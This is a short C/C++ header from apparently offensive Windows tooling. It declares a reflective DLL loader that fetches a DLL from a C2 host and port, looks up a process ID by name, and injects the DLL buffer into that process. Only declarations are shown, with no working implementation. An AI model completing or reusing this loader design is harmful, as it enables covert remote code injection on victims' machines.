#pragma once

#ifndef INJECTOR_H
#define INJECTOR_H

#include <windows.h>
#include <winhttp.h>

#include "crt/vector.h"
#include "crt/Mystring.h"

struct ReflectiveLoader {
    Vector<BYTE> DllBuffer;
};

typedef HANDLE (WINAPI *pCreateToolhelp32Snapshot)(DWORD dwFlags, DWORD th32ProcessID);

typedef HANDLE (WINAPI *pOpenProcess)(
    DWORD dwDesiredAccess,
    BOOL  bInheritHandle,
    DWORD dwProcessId);

ReflectiveLoader GetDll(const wchar_t* C2_HOST, const INTERNET_PORT C2_PORT);

DWORD GetPidByName(const wchar_t* name);

HMODULE LoadLibraryR(Vector<BYTE>& dllBuffer, DWORD targetPid, DWORD* outExitCode);

#endif // INJECTOR_H